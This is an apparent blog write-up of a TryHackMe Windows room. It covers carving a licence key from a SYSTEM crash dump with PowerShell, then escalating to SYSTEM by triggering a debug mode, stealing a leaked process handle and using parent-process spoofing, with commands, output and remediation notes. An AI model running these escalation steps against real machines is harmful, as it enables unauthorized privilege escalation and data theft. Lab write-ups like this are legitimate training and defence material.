---
title: "TryHackMe Hand-Me-Down: Crash Dump to a SYSTEM Handle"
date: 2026-12-25T18:40:00+05:30
lastmod: 2026-12-25T18:40:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-sq4/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - Side Quest
  - Windows
  - privilege escalation
  - reverse engineering
  - crash dump
  - handle hijack
  - parent process spoofing

draft: false
description: "Hand-Me-Down walkthrough: carve a monitoring agent licence key from a svchost crash dump, then steal a leaked SYSTEM handle and parent-process-spoof to a shell."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|

SQ4: Hand-Me-Down is the fourth stop of the 2026 Side Quest, after [The Unwinnable Game](/post/thm-room-sq1-unwinnable-game/), [Box Office](/post/thm-room-sq2-box-office-4npjbgdt/), and [Doctors Orders](/post/thm-room-sq3-doctors-orders/). It is a Medium, Windows reverse engineering box worth 60 points. The story: Cypher Creek inherited a "device health" monitoring agent from an old contractor, nobody really knows what it does any more, and the town wants it checked. That hand-me-down agent is the whole room.

You start with RDP as a low privileged user:

```
testuser : Timberline2026!
```

Two answers are wanted: the agent's licence key, and the root flag. Both of them live where a standard user is not supposed to look, so the room is really two reverse engineering problems stacked on top of each other.

## The agent on disk

The product is the "Timberline Device Health Agent." It installs in two places:

- `C:\Program Files\Timberline Systems\Device Health\` holds the binaries, including `TimberlineHealthTray.exe` (a tray helper that runs in your session) and the service DLL `TimberlineHealthCore.dll`.
- `C:\ProgramData\Timberline Systems\Device Health\` holds runtime state: a `logs\` folder, and a `crashdumps\` folder.

The core runs as a Windows service hosted inside `svchost.exe`, so it executes as `NT AUTHORITY\SYSTEM`. That detail matters for both flags.

A quick note before the real work: the box also ships a second, unrelated telemetry agent under `C:\badr`. That one is TryHackMe's own event collector (it labels Advent of Cyber player actions and phones home to a `thmk8s.com` cluster). It is a decoy for this room. There is no licence key, no password, and no privilege escalation inside it. If you go down that hole, like I did on a first pass, you will reverse a 70 MB .NET single file bundle and find nothing. The Timberline agent is the target. The password and the hostname (`TBL-JUMP-01`) both point at Timberline, not Badr.

## Flag 1: the licence key in a crash dump

The `crashdumps\` folder has a leftover minidump of the service process:

```
C:\ProgramData\Timberline Systems\Device Health\crashdumps\svchost.exe.4392.dmp
```

A crash dump of a SYSTEM process is a gift, because it contains that process's memory, including its Process Environment Block (PEB). The agent reads its licence key from an environment variable named `TDHA_LICENCE_KEY`, so the key is sitting in the dump as part of the environment strings.

The catch is encoding. Windows stores environment strings as UTF-16LE (wide) characters, so every character is followed by a null byte: `T\0D\0H\0A\0...`. Ordinary `strings`, `findstr`, and `Select-String` all miss it. `strings` splits on the null bytes, and `Select-String` reads line by line while a dump has no line structure.

When text tools fail, drop to bytes. Read the whole dump, then decode it as Unicode from both byte alignments (the string can start on an odd or even offset) and regex the key out:

```powershell
$dmp = "C:\ProgramData\Timberline Systems\Device Health\crashdumps\svchost.exe.4392.dmp"
$bytes = [System.IO.File]::ReadAllBytes($dmp)
foreach ($off in 0,1) {
    $t = [System.Text.Encoding]::Unicode.GetString($bytes, $off, $bytes.Length - $off)
    if ($t -match 'TDHA_LICENCE_KEY=([^\s\x00]+)') { "LICENCE_KEY=" + $Matches[1]; break }
}
```

If you prefer offline tooling, copy the dump off the box and run `strings -el` (the `-el` flag reads 16-bit little-endian), then grep for `TDHA_LICENCE_KEY`. Same result.

The value that comes back is the user flag:

```
LICENCE_KEY=THM{cr4sh_dump5_n3v3r_f0rg3t}
```

## Flag 2: debug mode, a leaked handle, and parent-process spoofing

Root comes from understanding what the agent "really does," exactly as the brief hints. Reversing `TimberlineHealthCore.dll` turns up a developer convenience that never got removed, and it chains into a clean SYSTEM escalation.

### Step 1: flip the service into debug mode

At service startup, the core checks for a trigger file:

```
C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log
```

If that file exists, the SYSTEM service relaunches the tray helper with a `/debug` switch. The `logs\` directory has weak permissions: `BUILTIN\Users` can write and add files there. So a standard user can plant the trigger:

```powershell
New-Item "C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log" -Force -ItemType File
```

The important subtlety is that the check runs only when the tray starts, not continuously. The tray is already running in your session, so planting the file changes nothing until the tray restarts. Kill it and let the service respawn it:

```powershell
Get-Process TimberlineHealthTray | Stop-Process -Force
Start-Sleep -Seconds 25
```

Confirm the new tray came back with the switch:

```powershell
Get-CimInstance Win32_Process -Filter "Name='TimberlineHealthTray.exe'" |
  Select-Object ProcessId, ParentProcessId, CommandLine
```

```
ProcessId ParentProcessId CommandLine
--------- --------------- -----------
      736            2388 "C:\Program Files\Timberline Systems\Device Health\TimberlineHealthTray.exe" /debug
```

### Step 2: the leaked handle

In debug mode, the tray opens a `PROCESS_ALL_ACCESS` handle to its parent, the SYSTEM `svchost.exe` (PID 2388 above), presumably so a developer could poke at the service from the tray. It never closes it. That handle is a fully privileged reference to a SYSTEM process, held open by a medium integrity process you control.

You can see it with Sysinternals `handle.exe`, which is on the box in `C:\Tools\Sysinternals\`:

```powershell
& C:\Tools\Sysinternals\handle.exe -a -g -p 736 | Select-String "svchost"
```

A process handle with `PROCESS_CREATE_PROCESS` rights to a SYSTEM process is all you need. Windows lets you set the parent of a new process to an arbitrary process you hold a handle to, and the child inherits that parent's primary token. Point the parent at SYSTEM's svchost and your child becomes SYSTEM. This is parent-process spoofing, and it does not need a reboot or any service restart.

### Step 3: steal the handle and spawn SYSTEM

The exploit is small and runs entirely as `testuser`. Compiled inline with `Add-Type`, it does five things:

1. `OpenProcess` the tray with `PROCESS_DUP_HANDLE` (same user session, so this is allowed).
2. Enumerate every open handle on the system with `NtQuerySystemInformation(SystemExtendedHandleInformation)` and keep the ones owned by the tray PID.
3. `DuplicateHandle` each of the tray's handles into our own process and call `GetProcessId` on the copy. The one that resolves to the svchost PID is the leaked SYSTEM handle.
4. Build a `STARTUPINFOEX` attribute list and set `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` (0x00020000) to that stolen handle.
5. `CreateProcess` with `EXTENDED_STARTUPINFO_PRESENT`. The new process is parented to SYSTEM's svchost and runs with SYSTEM's token.

Never hardcode the PIDs or the raw handle number. They change on every respawn, which is why step 3 finds the handle dynamically rather than trusting a fixed value.

With the helper loaded as class `Z`, firing it is one line. Send the output to your own profile directory, because files a SYSTEM process creates under `C:\Windows\Temp` deny read back to a normal user, while `C:\Users\testuser\` inherits your full control:

```powershell
$tp = (Get-Process TimberlineHealthTray).Id
$sp = (Get-CimInstance Win32_Process -Filter "ProcessId=$tp").ParentProcessId
[Z]::Go($tp, $sp, 'cmd.exe /c whoami > C:\Users\testuser\who.txt & type "C:\Users\Administrator\Desktop\flag.txt" > C:\Users\testuser\root.txt')
```

The proof file confirms the token, and the Administrator desktop flag reads straight back:

```
nt authority\system
THM{4_d00r_k3pt_0p3n_f0r_y}
```

![SQ4 exploit output: licence key from the crash dump, the tray relaunched with /debug, a SYSTEM child process, and the root flag](/img/thm-sq4/02-exploit-output.png)

Both answers submit cleanly and the room ticks over to 100 percent.

## Why this works, and how to catch it

Three design choices stacked into a full compromise:

- A crash dump of a SYSTEM service was left world readable in a predictable folder, and it carried a secret from the process environment. Secrets in environment variables end up in dumps, in `procdump` output, and in error reports. Treat any dump of a privileged process as sensitive and store it somewhere only administrators can read.
- A debug switch gated on a file in a user writable directory let a standard user change how a SYSTEM service behaves. Debug hooks should check an administrator only path, or be stripped from release builds.
- A privileged handle held open by a lower privileged helper is a classic handle leak. The fix is to close handles promptly, and to never hand a `PROCESS_ALL_ACCESS` handle to a process running at a lower integrity level than the target.

For detection, the signals are loud if you look: a new `TDHADEBUG.log` under the agent's `logs\` folder, a tray process respawning with a `/debug` command line, and a `cmd.exe` or shell whose parent is `svchost.exe` but whose creator session is an interactive user. That last one, a SYSTEM child parented to svchost yet spawned from a user session, is the parent-process-spoof fingerprint. Sysmon event ID 1 with parent `svchost.exe` and an unexpected integrity jump is a good hunt.

Room solved 100%: 1 task, 2 answers.
